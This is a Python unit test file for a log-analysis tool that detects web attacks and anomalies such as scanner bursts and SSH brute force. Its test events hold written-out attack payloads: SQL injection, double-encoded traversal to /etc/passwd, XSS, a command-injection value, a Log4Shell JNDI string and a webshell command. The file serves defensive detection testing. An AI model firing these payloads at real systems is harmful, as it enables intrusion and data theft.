"""Unit tests for signature detection rules and behavioral anomaly engine."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
import unittest

from logsieve.hunters.anomaly import AnomalyDetector
from logsieve.hunters.rules import decode_payload, evaluate_event_rules
from logsieve.models import LogEvent


def _make_web_event(
    *,
    src_ip: str = "198.51.100.50",
    path: str = "/",
    query: str = "",
    status: int = 200,
    user_agent: str = "Mozilla/5.0",
    offset_sec: int = 0,
) -> LogEvent:
    ts = datetime(2026, 12, 7, 12, 0, 0, tzinfo=timezone.utc) + timedelta(seconds=offset_sec)
    return LogEvent(
        timestamp=ts,
        raw_timestamp=ts.isoformat(),
        src_ip=src_ip,
        source_file="test.log",
        line_number=1 + offset_sec,
        log_format="nginx",
        method="GET",
        path=path,
        query=query,
        status=status,
        user_agent=user_agent,
        event_type="web_access",
    )


class TestThreatHunters(unittest.TestCase):
    def test_iterative_url_decoding_sqli_and_lfi(self) -> None:
        # Single-encoded SQLi
        sqli_ev = _make_web_event(path="/items", query="id=1%27%20UNION%20SELECT%201%2C2--")
        sqli_findings = evaluate_event_rules(sqli_ev)
        self.assertTrue(any(f.category == "sqli" and f.mitre_id == "T1190" for f in sqli_findings))

        # Double-encoded LFI
        encoded_lfi = "%252e%252e%252f%252e%252e%252fetc%252fpasswd"
        self.assertIn("../../etc/passwd", decode_payload(encoded_lfi))
        lfi_ev = _make_web_event(path="/download", query=f"file={encoded_lfi}")
        lfi_findings = evaluate_event_rules(lfi_ev)
        self.assertTrue(any(f.category == "lfi" for f in lfi_findings))

    def test_xss_rce_log4shell_webshell_and_recon_rules(self) -> None:
        cases = [
            (_make_web_event(path="/search", query="q=%3Cscript%3Ealert(1)%3C/script%3E"), "xss", "T1190"),
            (_make_web_event(path="/ping", query="host=127.0.0.1%3B%20id"), "rce", "T1059"),
            (_make_web_event(path="/", user_agent="${jndi:ldap://example.invalid/a}"), "rce", "T1190"),
            (_make_web_event(path="/uploads/shell.php", query="cmd=whoami"), "webshell", "T1505.003"),
            (_make_web_event(path="/.env", status=404), "recon", "T1595"),
            (_make_web_event(path="/.git/config", status=404), "recon", "T1595"),
        ]
        for ev, expected_cat, expected_mitre in cases:
            findings = evaluate_event_rules(ev)
            self.assertTrue(
                any(f.category == expected_cat and f.mitre_id == expected_mitre for f in findings),
                msg=f"Expected {expected_cat}/{expected_mitre} for {ev.path}?{ev.query} ua={ev.user_agent}",
            )

    def test_anomaly_bursts_scanner_uas_and_ssh_bruteforce(self) -> None:
        detector = AnomalyDetector(
            window_seconds=60,
            scan_burst_threshold=5,
            error_5xx_threshold=3,
            ssh_bruteforce_threshold=4,
        )

        # Scanner UA + 404 burst + 500 spike
        emitted = []
        for idx in range(5):
            emitted.extend(
                detector.process(
                    _make_web_event(
                        src_ip="203.0.113.99",
                        path=f"/probe-{idx}",
                        status=404,
                        user_agent="sqlmap/1.8",
                        offset_sec=idx,
                    )
                )
            )
        for idx in range(3):
            emitted.extend(
                detector.process(
                    _make_web_event(
                        src_ip="203.0.113.99",
                        path="/api/crash",
                        status=500,
                        offset_sec=10 + idx,
                    )
                )
            )

        rule_ids = {f.rule_id for f in emitted}
        self.assertIn("LSV-ANOM-UA", rule_ids)
        self.assertIn("LSV-ANOM-SCAN", rule_ids)
        self.assertIn("LSV-ANOM-5XX", rule_ids)

        # SSH brute force followed by success
        ssh_emitted = []
        base_ts = datetime(2026, 12, 7, 13, 0, 0, tzinfo=timezone.utc)
        for idx in range(4):
            ssh_emitted.extend(
                detector.process(
                    LogEvent(
                        timestamp=base_ts + timedelta(seconds=idx),
                        raw_timestamp="",
                        src_ip="198.51.100.200",
                        source_file="auth.log",
                        line_number=idx + 1,
                        log_format="auth",
                        event_type="ssh_failed",
                        username="root",
                    )
                )
            )
        ssh_emitted.extend(
            detector.process(
                LogEvent(
                    timestamp=base_ts + timedelta(seconds=10),
                    raw_timestamp="",
                    src_ip="198.51.100.200",
                    source_file="auth.log",
                    line_number=10,
                    log_format="auth",
                    event_type="ssh_accepted",
                    username="root",
                )
            )
        )
        ssh_rules = {f.rule_id for f in ssh_emitted}
        self.assertIn("LSV-ANOM-SSH", ssh_rules)
        self.assertIn("LSV-ANOM-SSHSUC", ssh_rules)
